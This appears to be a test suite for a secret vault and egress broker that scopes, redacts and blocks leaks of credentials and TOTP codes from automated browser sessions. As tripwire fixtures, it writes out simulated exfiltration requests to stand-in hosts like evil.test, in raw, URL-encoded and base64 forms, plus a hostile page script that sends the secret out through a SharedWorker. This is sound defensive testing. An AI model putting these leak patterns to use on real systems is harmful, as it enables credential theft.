import { afterAll, beforeAll, describe, expect, setSystemTime, test } from "bun:test";
import { once } from "node:events";
import http from "node:http";
import net from "node:net";
import { type ExfilAttemptEvent, type ExfilEncoding, SecretVaultError } from "@belljar/contracts";
import type { QuietBrowserControl } from "../src/control.ts";
import { decodeBase32, generateTotp, HostEgressBroker, SecretVault } from "../src/egress.ts";
import { LocalLeaseProvider } from "../src/local-provider.ts";
import { FakeChrome, until } from "./fake-chrome.ts";

// `&` and `>` make every URL encoding distinct; the base64 form contains `+`, so base64 != base64url.
const SECRET = "Tr0ub4dor&3>x";
const B64 = Buffer.from(SECRET).toString("base64");
const B64URL = Buffer.from(SECRET).toString("base64url");
const ONCE = encodeURIComponent(SECRET);
const TWICE = encodeURIComponent(ONCE);
const LEAK_FORMS = [SECRET, ONCE, TWICE, B64.replace(/=+$/, ""), B64URL, "Tr0ub4dor&3%3Ex"];

function expectNoLeak(value: unknown): void {
  const text = JSON.stringify(value);
  for (const form of LEAK_FORMS) expect(text).not.toContain(form);
}

interface Upstream {
  srv: http.Server;
  origin: string;
  hits: Array<{ url: string; body: string }>;
}

async function upstream(): Promise<Upstream> {
  const hits: Upstream["hits"] = [];
  const srv = http.createServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (c: Buffer) => chunks.push(c));
    req.on("end", () => {
      hits.push({ url: req.url ?? "", body: Buffer.concat(chunks).toString("utf8") });
      res.writeHead(200, { "content-type": "text/plain" });
      res.end("ok");
    });
  });
  srv.listen(0, "127.0.0.1");
  await once(srv, "listening");
  return { srv, origin: `http://127.0.0.1:${(srv.address() as net.AddressInfo).port}`, hits };
}

function viaProxy(
  proxyPort: number,
  url: string,
  init: { method?: string; headers?: Record<string, string>; body?: string } = {},
): Promise<{ status: number; egress: string | undefined }> {
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: "127.0.0.1",
        port: proxyPort,
        method: init.method ?? (init.body === undefined ? "GET" : "POST"),
        path: url,
        headers: init.headers ?? {},
        agent: false,
      },
      (res) => {
        res.resume();
        res.on("end", () => {
          const egress = res.headers["x-belljar-egress"];
          resolve({ status: res.statusCode ?? 0, egress: typeof egress === "string" ? egress : undefined });
        });
      },
    );
    req.on("error", reject);
    req.end(init.body);
  });
}

function vaultFor(origin: string): SecretVault {
  const vault = new SecretVault();
  vault.register("api_key", SECRET, { allowedOrigins: [origin] });
  return vault;
}

describe("SecretVault", () => {
  test("register validates name, origins, and length, and the handle never carries plaintext", () => {
    const vault = new SecretVault();
    const invalid: Array<[string, string, readonly string[], number?]> = [
      ["", SECRET, ["https://a.test"]],
      ["has space", SECRET, ["https://a.test"]],
      ["k", SECRET, []],
      ["k", SECRET, ["*"]],
      ["k", SECRET, ["https://*.a.test"]],
      ["k", SECRET, ["not a url"]],
      ["k", SECRET, ["file:///etc/passwd"]],
      ["k", "12345", ["https://a.test"]],
      ["k", "123", ["https://a.test"], 4],
    ];
    for (const [name, value, allowedOrigins, minLength] of invalid) {
      const options = minLength === undefined ? { allowedOrigins } : { allowedOrigins, minLength };
      expect(() => vault.register(name, value, options)).toThrow(SecretVaultError);
    }
    expect(vault.size).toBe(0);

    const handle = vault.register("api_key", SECRET, {
      allowedOrigins: ["https://App.Example.com:443/login", "https://app.example.com"],
    });
    expect(handle).toEqual({ name: "api_key", allowedOrigins: ["https://app.example.com"] });
    expect(vault.register("pin", "4242", { allowedOrigins: ["https://a.test"], minLength: 4 }).name).toBe(
      "pin",
    );
    expectNoLeak(handle);
    expectNoLeak(vault.list());
    expect(vault.list().map((h) => h.name)).toEqual(["api_key", "pin"]);
  });

  test("resolveForOrigin fails closed on unknown secrets and every origin outside scope", () => {
    const vault = vaultFor("https://app.example.com");
    expect(vault.resolveForOrigin("api_key", "https://app.example.com")).toBe(SECRET);
    expect(vault.resolveForOrigin("api_key", "https://app.example.com/deep/path?x=1")).toBe(SECRET);

    const codeOf = (fn: () => unknown): string => {
      try {
        fn();
      } catch (error) {
        if (error instanceof SecretVaultError) return error.code;
      }
      return "no_error";
    };
    expect(codeOf(() => vault.resolveForOrigin("missing", "https://app.example.com"))).toBe("unknown_secret");
    for (const origin of [
      "https://evil.test",
      "http://app.example.com",
      "https://app.example.com.evil.test",
      "https://app.example.com:8443",
      "about:blank",
      "",
    ]) {
      expect(codeOf(() => vault.resolveForOrigin("api_key", origin))).toBe("origin_not_allowed");
    }

    vault.delete("api_key");
    expect(codeOf(() => vault.resolveForOrigin("api_key", "https://app.example.com"))).toBe("unknown_secret");
    vault.register("api_key", SECRET, { allowedOrigins: ["https://app.example.com"] });
    vault.clear();
    expect(vault.list()).toEqual([]);
  });

  test("redact replaces raw and encoded variants, including base64 at any byte alignment", () => {
    const vault = vaultFor("https://app.example.com");
    const basic = Buffer.from(`user:${SECRET}`).toString("base64");
    const text = [SECRET, ONCE, TWICE, B64, B64URL, basic, "Tr0ub4dor&3%3Ex"].join(" | ");
    const redacted = vault.redact(text);
    expectNoLeak(redacted);
    expect(redacted).toContain("[REDACTED:api_key]");
    expect(vault.redact("nothing to see")).toBe("nothing to see");
  });
});

describe("SecretVault scoping, streaming, and snapshot redaction", () => {
  test("a principal-scoped secret is unknown to every other principal, even on its allowed origin", () => {
    const vault = new SecretVault();
    const handle = vault.register("tenant_a_pw", SECRET, {
      allowedOrigins: ["https://app.example.com"],
      principalId: "tenant-a",
    });
    expect(handle.principalId).toBe("tenant-a");
    expect(vault.resolveForOrigin("tenant_a_pw", "https://app.example.com", "tenant-a")).toBe(SECRET);
    for (const principal of ["tenant-b", undefined]) {
      let code = "no_error";
      try {
        vault.resolveForOrigin("tenant_a_pw", "https://app.example.com", principal);
      } catch (error) {
        if (error instanceof SecretVaultError) code = error.code;
      }
      expect(code).toBe("unknown_secret");
    }
  });

  test("inspectOutbound scans the whole body, not just a prefix", () => {
    const vault = vaultFor("https://app.example.com");
    const padded = `${"x".repeat(400 * 1024)}${SECRET}`;
    expect(vault.inspectOutbound({ url: "https://evil.test/pad", body: padded })?.location).toBe("body");
    expect(vault.inspectOutbound({ url: "https://evil.test/pad", body: Buffer.from(padded) })?.encoding).toBe(
      "raw",
    );
  });

  test("bodyScanner catches a secret split across any chunk boundary and never forwards a prefix of it", () => {
    const vault = vaultFor("https://app.example.com");
    expect(vault.bodyScanner("https://app.example.com/ok")).toBeNull();
    const body = Buffer.from(`${"p".repeat(64)}${SECRET}${"q".repeat(16)}`);
    for (let split = 1; split < body.length; split++) {
      const scanner = vault.bodyScanner("https://evil.test/c");
      if (!scanner) throw new Error("expected a scanner for an out-of-scope origin");
      const first = scanner.push(body.subarray(0, split));
      const second = first.exfil ? first : scanner.push(body.subarray(split));
      expect(second.exfil?.secretName).toBe("api_key");
      const forwarded = Buffer.concat([first.forward, first.exfil ? Buffer.alloc(0) : second.forward]);
      expect(forwarded.toString()).not.toContain(SECRET.slice(0, 2));
    }
    const clean = vault.bodyScanner("https://evil.test/c");
    const payload = Buffer.from("z".repeat(1000));
    const out = Buffer.concat([clean?.push(payload.subarray(0, 500)).forward ?? Buffer.alloc(0)]);
    const rest = clean?.push(payload.subarray(500));
    expect(rest?.exfil).toBeNull();
    expect(Buffer.concat([out, rest?.forward ?? Buffer.alloc(0), clean?.end() ?? Buffer.alloc(0)])).toEqual(
      payload,
    );
  });

  test("WebSockets are allowed only to origins every registered secret allows", () => {
    const vault = new SecretVault();
    expect(vault.allowsWebSocket("wss://anywhere.test/ws")).toBe(true);
    vault.register("a", SECRET, {
      allowedOrigins: ["https://app.example.com", "https://shared.example.com"],
    });
    vault.register("b", "another-secret-value", { allowedOrigins: ["https://shared.example.com"] });
    expect(vault.sharedOrigins()).toEqual(["https://shared.example.com"]);
    expect(vault.allowsWebSocket("wss://shared.example.com/ws")).toBe(true);
    expect(vault.allowsWebSocket("wss://app.example.com/ws")).toBe(false);
    expect(vault.allowsWebSocket("ws://evil.test/ws")).toBe(false);
  });

  test("redact also covers whitespace-collapsed and ellipsis-truncated renderings", () => {
    const vault = new SecretVault();
    const long = `tok_${"A1b2C3d4".repeat(20)}`;
    vault.register("long", long, { allowedOrigins: ["https://app.example.com"] });
    vault.register("spaced", "correct  horse\tbattery", { allowedOrigins: ["https://app.example.com"] });
    const tree = `textbox "Token" @e1 val="${long.slice(0, 119)}…"\ntextbox "Phrase" @e2 val="correct horse battery"`;
    const redacted = vault.redact(tree);
    expect(redacted).toBe(
      'textbox "Token" @e1 val="[REDACTED:long]"\ntextbox "Phrase" @e2 val="[REDACTED:spaced]"',
    );
    expect(vault.redact("Read more…")).toBe("Read more…");
  });

  const ALLOWED = { allowedOrigins: ["https://app.example.com"] };
  test.each([
    ["4111 1111 1111 1111 or 4111-1111-1111-1111", "[REDACTED:card] or [REDACTED:card]"],
    ["Visa4111 1111 1111 1111, 4111 1111…", "Visa[REDACTED:card], [REDACTED:card]"],
    ["HUNTER-GREEN-42, Hunter Green 42", "[REDACTED:pw], [REDACTED:pw]"],
    ["İ 482\u200b913 𝒳 482\u00ad913", "İ [REDACTED:code] 𝒳 [REDACTED:code]"],
    ["4111 1111 1111 111112/27", "[REDACTED:card]12/27"],
    [
      "482\u202a913, 482\ufe0f913, 482\ue000913, 4 | 8 | 2 | 9 | 1 | 3",
      Array(4).fill("[REDACTED:code]").join(", "),
    ],
    ["HUNTER-GREEN-42-BLUE-TIGER", "[REDACTED:pw]"],
    ["İSTANBUL-KAPI, ISTANBUL KAPI, STRASSE 2024", "[REDACTED:tr], [REDACTED:tr], [REDACTED:de]"],
    ["Order 1482 9137, 482914, 482 91, 1,482,913", "Order 1482 9137, 482914, 482 91, 1,482,913"],
  ])("redact covers what is still read as the secret, and nothing like it: %s", (text, shown) => {
    const vault = new SecretVault();
    vault.register("card", "4111111111111111", ALLOWED);
    vault.register("code", "482913", ALLOWED);
    vault.register("pw", "hunter-green-42", ALLOWED);
    vault.register("other", "green-42-blue-tiger", ALLOWED);
    vault.register("tr", "istanbul-kapi", ALLOWED);
    vault.register("de", "straße-2024", ALLOWED);
    expect(vault.redact(text)).toBe(shown);
    expect(vault.redact(shown)).toBe(shown);
  });

  test("a secret in several texts beside each other is covered where it takes up all of each", () => {
    const vault = new SecretVault();
    vault.register("code", "482913", ALLOWED);
    const hidden = "[REDACTED:code]";
    expect(vault.redactRow([..."482913"])).toEqual(Array(6).fill(hidden));
    expect(vault.redactRow(["7", "482", "", "913", "7"])).toEqual(["7", hidden, "", hidden, "7"]);
    for (const other of [["$482", "913 items"], ["1482", "913"], [..."482914"]])
      expect(vault.redactRow(other)).toEqual(other);
  });

  test("no page holds up a server that has many or long secrets", () => {
    const vault = new SecretVault();
    const marks = (i: number) => `k${i * 7919}$Wq&é"${i}\\/+xK9pZ`;
    for (let i = 0; i < 60; i++) vault.register(`s${i}`, marks(i), ALLOWED);
    vault.register("long", "ab".repeat(8_000), ALLOWED);
    const beginnings = Array.from({ length: 60 }, (_, i) => `${marks(i).slice(0, 12).toUpperCase()}… `).join(
      "",
    );
    for (const text of ["…".repeat(300_000), "Read more… ".repeat(50_000), beginnings.repeat(300)]) {
      const start = performance.now();
      const shown = vault.redact(text);
      expect(performance.now() - start).toBeLessThan(1_000);
      expect(shown.includes("K0$WQ")).toBe(false);
      expect(shown === text).toBe(text !== beginnings.repeat(300));
    }
    const start = performance.now();
    expect(vault.redact(`${"AB".repeat(300_000)}${"AB".repeat(7_999)}`)).toBe("[REDACTED:long]");
    expect(vault.redact(`${"AB".repeat(7_999)} `.repeat(40).replaceAll(" ", "!"))).not.toContain("[");
    expect(performance.now() - start).toBeLessThan(2_000);
  });
});

describe("HostEgressBroker exfiltration tripwire", () => {
  let allowed: Upstream;
  let evil: Upstream;
  let broker: HostEgressBroker;
  const events: ExfilAttemptEvent[] = [];

  beforeAll(async () => {
    allowed = await upstream();
    evil = await upstream();
    broker = await HostEgressBroker.start({ onExfilAttempt: (event) => events.push(event) });
    const policy = { allowLoopbackOrigins: [allowed.origin, evil.origin] };
    broker.bind("lease-secret", 1, policy, undefined, vaultFor(allowed.origin));
  });

  afterAll(async () => {
    await broker.close();
    allowed.srv.close();
    evil.srv.close();
  });

  const cases: Array<{
    name: string;
    path: string;
    init?: { headers?: Record<string, string>; body?: string };
    location: ExfilAttemptEvent["location"];
    encoding: ExfilEncoding;
  }> = [
    { name: "raw in path", path: `/c/${SECRET}`, location: "url", encoding: "raw" },
    { name: "url-encoded query", path: `/c?s=${ONCE}`, location: "url", encoding: "url_encoded" },
    { name: "double-encoded query", path: `/c?s=${TWICE}`, location: "url", encoding: "double_url_encoded" },
    { name: "base64 query", path: `/c?s=${B64}`, location: "url", encoding: "base64" },
    { name: "base64url query", path: `/c?s=${B64URL}`, location: "url", encoding: "base64url" },
    {
      name: "raw header",
      path: "/h",
      init: { headers: { "x-token": SECRET } },
      location: "header",
      encoding: "raw",
    },
    {
      name: "basic auth header (shifted base64)",
      path: "/h",
      init: { headers: { authorization: `Basic ${Buffer.from(`user:${SECRET}`).toString("base64")}` } },
      location: "header",
      encoding: "base64",
    },
    {
      name: "json body",
      path: "/b",
      init: { body: JSON.stringify({ password: SECRET }), headers: { "content-type": "application/json" } },
      location: "body",
      encoding: "raw",
    },
    {
      name: "form body",
      path: "/b",
      init: { body: `p=${ONCE}`, headers: { "content-type": "application/x-www-form-urlencoded" } },
      location: "body",
      encoding: "url_encoded",
    },
    { name: "base64url body", path: "/b", init: { body: B64URL }, location: "body", encoding: "base64url" },
  ];

  for (const c of cases) {
    test(`blocks ${c.name} to a disallowed origin`, async () => {
      const before = events.length;
      const res = await viaProxy(broker.port, `${evil.origin}${c.path}`, c.init);
      expect(res).toEqual({ status: 403, egress: "exfiltration_blocked" });
      expect(evil.hits).toEqual([]);
      const event = events[before];
      expect(events.length).toBe(before + 1);
      expect(event?.secretName).toBe("api_key");
      expect(event?.targetOrigin).toBe(evil.origin);
      expect(event?.location).toBe(c.location);
      expect(event?.encoding).toBe(c.encoding);
      expect(event?.url.startsWith(evil.origin)).toBe(true);
      expectNoLeak(event);
      const receipt = broker.getReceipts().at(-1);
      expect(receipt?.allowed).toBe(false);
      expect(receipt?.blockedReason).toBe("exfiltration_blocked");
      expectNoLeak(receipt);
    });
  }

  test("lets the secret reach its allowed origin and scrubs it from receipts", async () => {
    const getRes = await viaProxy(broker.port, `${allowed.origin}/login?p=${ONCE}`);
    const postRes = await viaProxy(broker.port, `${allowed.origin}/login`, {
      body: JSON.stringify({ password: SECRET }),
      headers: { "x-token": SECRET },
    });
    expect(getRes.status).toBe(200);
    expect(postRes.status).toBe(200);
    expect(allowed.hits.map((h) => h.body)).toContain(JSON.stringify({ password: SECRET }));
    const receipts = broker.getReceipts().filter((r) => r.origin === allowed.origin);
    expect(receipts.length).toBe(2);
    expect(receipts[0]?.url).toContain("[REDACTED:api_key]");
    expectNoLeak(receipts);
  });

  test("blocks a secret padded past the 256 KiB buffered window", async () => {
    const before = events.length;
    const res = await viaProxy(broker.port, `${evil.origin}/pad`, {
      body: `${"x".repeat(400 * 1024)}${SECRET}`,
    });
    expect(res.status).toBe(403);
    expect(evil.hits.filter((h) => h.body.includes(SECRET))).toEqual([]);
    expect(events.slice(before).map((e) => [e.location, e.encoding])).toEqual([["body", "raw"]]);
    evil.hits.length = 0;
  });

  test("refuses WebSocket upgrades and plaintext tunnels to origins a secret is not allowed on", async () => {
    const upgrade = await viaProxy(broker.port, `${evil.origin}/ws`, {
      headers: { connection: "Upgrade", upgrade: "websocket" },
    });
    expect(upgrade).toEqual({ status: 403, egress: "secret_websocket_blocked" });

    const before = events.length;
    const authority = evil.origin.replace("http://", "");
    const sock = net.connect(broker.port, "127.0.0.1");
    await once(sock, "connect");
    sock.write(`CONNECT ${authority} HTTP/1.1\r\nHost: ${authority}\r\n\r\n`);
    await once(sock, "data");
    sock.write(
      `GET /ws?q=${ONCE} HTTP/1.1\r\nHost: ${authority}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n`,
    );
    await once(sock, "close");
    expect(evil.hits).toEqual([]);
    expect(events.slice(before).map((e) => [e.location, e.encoding])).toEqual([["url", "url_encoded"]]);
    expect(broker.getReceipts().at(-1)?.blockedReason).toBe("exfiltration_blocked");
  });

  test("streams large clean bodies past the scan window intact", async () => {
    const big = "a".repeat(1024 * 1024);
    const res = await viaProxy(broker.port, `${evil.origin}/upload`, { body: big });
    expect(res.status).toBe(200);
    expect(evil.hits.at(-1)?.body.length).toBe(big.length);
    evil.hits.length = 0;
  });

  test("scans bodies sent at once in short steps, one for each turn of everything else", async () => {
    const vault = vaultFor(allowed.origin);
    const scannerFor = vault.bodyScanner.bind(vault);
    let turns = 0;
    let open = true;
    const count = () => {
      turns++;
      if (open) setImmediate(count);
    };
    const steps = new Map<number, number>();
    let longest = 0;
    vault.bodyScanner = (url) => {
      const scanner = scannerFor(url);
      return (
        scanner && {
          push(chunk) {
            longest = Math.max(longest, chunk.length);
            steps.set(turns, (steps.get(turns) ?? 0) + 1);
            return scanner.push(chunk);
          },
          end: () => scanner.end(),
        }
      );
    };
    const own = await HostEgressBroker.start();
    own.bind("lease-turns", 1, { allowLoopbackOrigins: [evil.origin] }, undefined, vault);
    count();
    try {
      const size = 700 * 1024;
      const sends = Array.from({ length: 4 }, (_, i) =>
        viaProxy(own.port, `${evil.origin}/upload`, { body: String(i).repeat(size) }),
      );
      expect((await Promise.all(sends)).map((res) => res.status)).toEqual([200, 200, 200, 200]);
      expect(evil.hits.map((hit) => hit.body).sort()).toEqual(
        ["0", "1", "2", "3"].map((d) => d.repeat(size)),
      );
      expect([longest, Math.max(...steps.values())]).toEqual([16 * 1024, 1]);
    } finally {
      open = false;
      evil.hits.length = 0;
      await own.close();
    }
  });
});

/** A page whose requests pause for a session with `vault`. */
async function pausing(vault: SecretVault, answers = {}) {
  const chrome = new FakeChrome(answers);
  const events: ExfilAttemptEvent[] = [];
  const control = await chrome.control({ secretVault: vault, onExfilAttempt: (event) => events.push(event) });
  /** What becomes of a request that Chrome holds back. */
  const verdict = async (requestId: string, request: object, networkId?: string) => {
    const paused = { requestId, networkId, resourceType: "Fetch", request: { method: "POST", ...request } };
    chrome.say("Fetch.requestPaused", paused);
    const answers = () => chrome.asked.filter(({ params }) => params.requestId === requestId);
    const isAnswer = ({ method }: { method: string }) => method.startsWith("Fetch.");
    await until(() => answers().some(isAnswer), `an answer to ${requestId}`);
    const answer = answers().find(isAnswer);
    return answer?.params.errorReason ?? answer?.method;
  };
  return { chrome, control, events, verdict };
}
const GO = "Fetch.continueRequest";

describe("a page's requests when the session has a secret", () => {
  test("one that would carry it elsewhere never leaves; one to its own site does", async () => {
    const vault = vaultFor("https://app.example.com");
    const { chrome, control, events, verdict } = await pausing(vault);
    const base64 = (text: string) => Buffer.from(text).toString("base64");
    const body = { hasPostData: true, postDataEntries: [{ bytes: base64(JSON.stringify({ k: SECRET })) }] };
    expect(await verdict("r-url", { url: `https://evil.test/c?s=${B64URL}`, method: "GET" })).toBe(
      "AccessDenied",
    );
    expect(await verdict("r-body", { url: "https://evil.test/collect", ...body })).toBe("AccessDenied");
    const padded = { url: "https://evil.test/pad", postData: `${"x".repeat(400 * 1024)}${SECRET}` };
    expect(await verdict("r-pad", padded)).toBe("AccessDenied");
    const login = { url: "https://app.example.com/login", headers: { authorization: `Bearer ${SECRET}` } };
    expect(await verdict("r-ok", { ...login, postData: `p=${ONCE}` })).toBe(GO);

    expect(events.map((e) => [e.location, e.encoding])).toEqual([
      ["url", "base64url"],
      ["body", "raw"],
      ["body", "raw"],
    ]);
    expectNoLeak(events);
    const blocked = control.networkReceipts().filter((r) => r.blockedReason === "exfiltration_blocked");
    expect(blocked.map((r) => r.requestId)).toEqual(["r-url", "r-body", "r-pad"]);
    expectNoLeak(control.networkReceipts());

    // A socket cannot be looked into, so it only opens to where every secret may go.
    const open = () =>
      chrome
        .of("Network.emulateNetworkConditionsByRule")
        .map(({ params }) => params.matchedNetworkConditions)
        .map((rules) => rules.filter((rule: { offline?: boolean }) => !rule.offline))
        .map((rules) => rules.map((rule: { urlPattern: string }) => rule.urlPattern));
    expect(open()).toEqual([["wss://app.example.com/*"]]);
    vault.register("other_key", "0th3r-s3cret!", { allowedOrigins: ["https://other.example.com"] });
    expect(await verdict("r-next", { url: "https://app.example.com/next", method: "GET" })).toBe(GO);
    expect(open()).toEqual([["wss://app.example.com/*"], []]);
    await control.close();
  });

  test("a body nobody can read does not leave for a place the secret is not for", async () => {
    const answers = {
      "Network.getRequestPostData": () => {
        throw new Error("No post data available");
      },
    };
    const { control, events, verdict } = await pausing(vaultFor("https://app.example.com"), answers);
    const upload = { url: "https://evil.test/upload", hasPostData: true };
    const file = { postDataEntries: [{ bytes: Buffer.from("--b").toString("base64") }, {}] };
    expect(await verdict("r-fetch-fails", upload, "net-1")).toBe("AccessDenied");
    expect(await verdict("r-no-id", upload)).toBe("AccessDenied");
    expect(await verdict("r-file", { ...upload, ...file })).toBe("AccessDenied");
    const clean = [{ bytes: Buffer.from("hello").toString("base64") }];
    expect(await verdict("r-inline", { ...upload, postDataEntries: clean })).toBe(GO);
    const own = { url: "https://app.example.com/upload", hasPostData: true, postDataEntries: [{}] };
    expect(await verdict("r-allowed", own, "net-2")).toBe(GO);
    expect(events.map((e) => [e.secretName, e.location, e.encoding])).toEqual(
      Array(3).fill(["api_key", "body", "unscannable"]),
    );
    const reasons = control.networkReceipts().map((r) => r.blockedReason);
    expect(reasons).toEqual(Array(3).fill("exfiltration_unscannable_body"));
    await control.close();
  });

  test("a header that may hide a copy waits for what Chrome really sends, and goes nowhere without it", async () => {
    const { chrome, control, events, verdict } = await pausing(vaultFor("https://app.example.com"));
    // Chrome drops bytes from the headers of a paused request, here the start of the secret.
    const rest = SECRET.slice(3);
    const url = "https://evil.test/beacon";
    // It says no more of a request made as its page is left.
    expect(await verdict("left-plain", { url, headers: { "x-api-key": "k-1" } })).toBe(GO);
    expect(await verdict("left-suspect", { url, headers: { "x-d": rest } })).toBe("AccessDenied");
    expect(events.map((e) => [e.location, e.encoding])).toEqual([["header", "unscannable"]]);
    // The receipt says which header it was, not what was left of the secret in it.
    const [receipt] = control.networkReceipts();
    expect([receipt?.blockedReason, receipt?.requestHeaders]).toEqual([
      "exfiltration_unscannable_header",
      { "x-d": "[REDACTED]" },
    ]);
    for (const [requestId, exact, outcome] of [
      ["late-honest", `caf\u00e9 ${rest}`, GO],
      ["late-copy", `\u00f0${SECRET}`, "AccessDenied"],
    ] as const) {
      const answer = verdict(requestId, { url, headers: { "x-d": rest } }, requestId);
      await Bun.sleep(30);
      expect(chrome.asked.some(({ params }) => params.requestId === requestId)).toBe(false);
      const request = { url, method: "POST", headers: { "x-d": exact } };
      chrome.say("Network.requestWillBeSent", { requestId, request }, "sess-A");
      expect([requestId, await answer]).toEqual([requestId, outcome]);
    }
    await control.close();
  });

  test("a page cannot show a secret in the method or the host of a receipt", async () => {
    const vault = new SecretVault();
    const allowedOrigins = ["https://app.example.com"];
    vault.register("lower", "w0rd-pass", { allowedOrigins });
    vault.register("upper", "W0RD-PASS", { allowedOrigins });
    const { control, events, verdict } = await pausing(vault);
    const request = { url: "https://w0rd-pass.evil.test/", method: "W0RD-PASS" };
    expect(await verdict("r-host", request)).toBe("AccessDenied");
    const [receipt] = control.networkReceipts();
    expect([receipt?.method, receipt?.host, receipt?.origin, events[0]?.targetOrigin]).toEqual([
      "[REDACTED:upper]",
      "[REDACTED:lower].evil.test",
      "https://[REDACTED:lower].evil.test",
      "https://[REDACTED:lower].evil.test",
    ]);
    await control.close();
  });

  test("a check that breaks stops the request, and one that was refused stays refused", async () => {
    const { chrome, control, verdict } = await pausing(vaultFor("https://app.example.com"), {
      "Fetch.continueRequest": () => {
        throw new Error("Invalid InterceptionId");
      },
    });
    await verdict("r-1", { url: "https://app.example.com/", method: "GET" });
    await until(() => chrome.of("Fetch.failRequest").length === 1, "the request to be stopped");
    await control.close();
  });
});

describe("RFC 6238 TOTP secrets", () => {
  // RFC 6238 appendix B: the SHA-1 seed is ASCII "12345678901234567890".
  const RFC_SEED = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ";

  test("generateTotp matches the RFC 6238 SHA-1 vectors (6-digit truncation)", () => {
    const key = decodeBase32(RFC_SEED);
    expect(key.toString("ascii")).toBe("12345678901234567890");
    for (const [seconds, code] of [
      [59, "287082"],
      [1111111109, "081804"],
      [1111111111, "050471"],
      [1234567890, "005924"],
      [2000000000, "279037"],
      [20000000000, "353130"],
    ] as const) {
      expect(generateTotp(key, seconds * 1000)).toBe(code);
    }
    // Authenticator-style grouping, lowercase, and padding decode to the same key.
    expect(decodeBase32("gezd gnbv-gy3t qojq GEZDGNBVGY3TQOJQ====").equals(key)).toBe(true);
    expect(() => decodeBase32("not base32!")).toThrow(SecretVaultError);
  });

  test("a TOTP secret resolves to the current code on its origin, and the seed never leaves", () => {
    const vault = new SecretVault();
    const handle = vault.register("otp", RFC_SEED, {
      allowedOrigins: ["https://login.example.com"],
      type: "totp",
    });
    expect(handle).toEqual({ name: "otp", allowedOrigins: ["https://login.example.com"], type: "totp" });
    expect(JSON.stringify(handle)).not.toContain(RFC_SEED);

    const code = vault.resolveForOrigin("otp", "https://login.example.com/mfa");
    expect(code).toMatch(/^\d{6}$/);
    expect(code).toBe(generateTotp(decodeBase32(RFC_SEED)));
    expect(() => vault.resolveForOrigin("otp", "https://evil.test/")).toThrow(SecretVaultError);

    // The issued code and the seed (any grouping) are redacted from traces and snapshots.
    expect(vault.redact(`code=${code} seed=${RFC_SEED}`)).toBe("code=[REDACTED:otp] seed=[REDACTED:otp]");
    // The issued code trips the exfiltration wire off-origin; the allowed origin still gets it.
    expect(vault.inspectOutbound({ url: `https://evil.test/c?otp=${code}` })).toMatchObject({
      secretName: "otp",
      location: "url",
    });
    expect(
      vault.inspectOutbound({ url: "https://evil.test/c", body: `{"seed":"${RFC_SEED.toLowerCase()}"}` }),
    ).toBe(null);
    expect(
      vault.inspectOutbound({ url: "https://evil.test/c", body: `{"seed":"${RFC_SEED}"}` }),
    ).toMatchObject({
      location: "body",
    });
    expect(vault.inspectOutbound({ url: "https://login.example.com/mfa", body: `otp=${code}` })).toBe(null);
  });

  test("a code is guarded from when it is handed out until it stops working, and redacted for good", () => {
    const vault = new SecretVault();
    vault.register("otp", RFC_SEED, { allowedOrigins: ["https://login.example.com"], type: "totp" });
    const isBlocked = () => vault.inspectOutbound({ url: "https://evil.test/?otp=081804" }) !== null;
    try {
      setSystemTime(1111111109_000);
      expect(isBlocked()).toBe(false);
      expect(vault.resolveForOrigin("otp", "https://login.example.com/mfa")).toBe("081804");
      expect(isBlocked()).toBe(true);
      setSystemTime(1111111109_000 + 60_000);
      expect(isBlocked()).toBe(false);
      expect(vault.redact("081804")).toBe("[REDACTED:otp]");
    } finally {
      setSystemTime();
    }
  });

  test("an issued TOTP code is guarded and redacted in the same encodings as a literal secret", () => {
    const vault = new SecretVault();
    vault.register("otp", RFC_SEED, { allowedOrigins: ["https://login.example.com"], type: "totp" });
    const code = vault.resolveForOrigin("otp", "https://login.example.com/mfa");
    const basic = Buffer.from(`alice:${code}`).toString("base64");
    for (const payload of [`Basic ${basic}`, Buffer.from(`xy${code}`).toString("base64url")]) {
      const hit = vault.inspectOutbound({ url: "https://evil.test/c", headers: { authorization: payload } });
      expect(hit).toMatchObject({ secretName: "otp", location: "header" });
      expect(hit?.encoding).toMatch(/^base64/);
      expect(vault.redact(payload)).toContain("[REDACTED:otp]");
    }
    expect(
      vault.inspectOutbound({
        url: "https://login.example.com/mfa",
        headers: { authorization: `Basic ${basic}` },
      }),
    ).toBe(null);
  });

  test("weak, malformed, or untyped TOTP seeds are refused at registration", () => {
    const vault = new SecretVault();
    const register = (value: string, type?: string) =>
      vault.register("otp", value, {
        allowedOrigins: ["https://login.example.com"],
        ...(type ? { type: type as "totp" } : {}),
      });
    expect(() => register("JBSWY3DP", "totp")).toThrow(SecretVaultError); // 40 bits
    expect(() => register("JBSWY3DPEHPK3PX!", "totp")).toThrow(SecretVaultError);
    expect(() => register("JBSWY3DPEHPK3PXP", "hotp")).toThrow(SecretVaultError);
    expect(register("JBSWY3DPEHPK3PXP", "totp").type).toBe("totp");
  });
});

describe("vault tripwire on real Chrome child targets", () => {
  const SECRET = "Tr0ub4dor&3>x-worker";
  const served: string[] = [];
  const exfil: ExfilAttemptEvent[] = [];
  let srv: http.Server;
  let top = "";
  let other = "";
  let provider: LocalLeaseProvider;
  let control: QuietBrowserControl;
  let end: () => Promise<void>;

  beforeAll(async () => {
    srv = http.createServer((req, res) => {
      const path = new URL(req.url ?? "/", "http://x").pathname;
      served.push(path);
      const worker = (body: string) =>
        `URL.createObjectURL(new Blob([${JSON.stringify(body)}], { type: "text/javascript" }))`;
      const pages: Record<string, string> = {
        // A hostile script on the secret's own origin hands the secret to a SharedWorker for exfiltration.
        "/host": `<script>
          new SharedWorker(${worker(`fetch("${top}/probe-shared"); fetch("${other}/steal?p=" + encodeURIComponent(${JSON.stringify(SECRET)}))`)});
        </script><iframe src="${other}/child"></iframe>`,
        "/child": `<script>fetch("${other}/probe-oopif-early");</script>`,
      };
      const page = pages[path];
      res.writeHead(200, { "content-type": "text/html; charset=utf-8", "access-control-allow-origin": "*" });
      res.end(page ? `<!doctype html><html><body>${page}</body></html>` : "ok");
    });
    srv.listen(0);
    await once(srv, "listening");
    const port = (srv.address() as net.AddressInfo).port;
    // 127.0.0.1 and localhost are different sites, so the iframe runs out of process.
    top = `http://127.0.0.1:${port}`;
    other = `http://localhost:${port}`;
    provider = new LocalLeaseProvider({
      warmPoolSize: 0,
      maxConcurrent: 1,
      onExfilAttempt: (e) => exfil.push(e),
    });
    const deadline = Date.now() + 120_000;
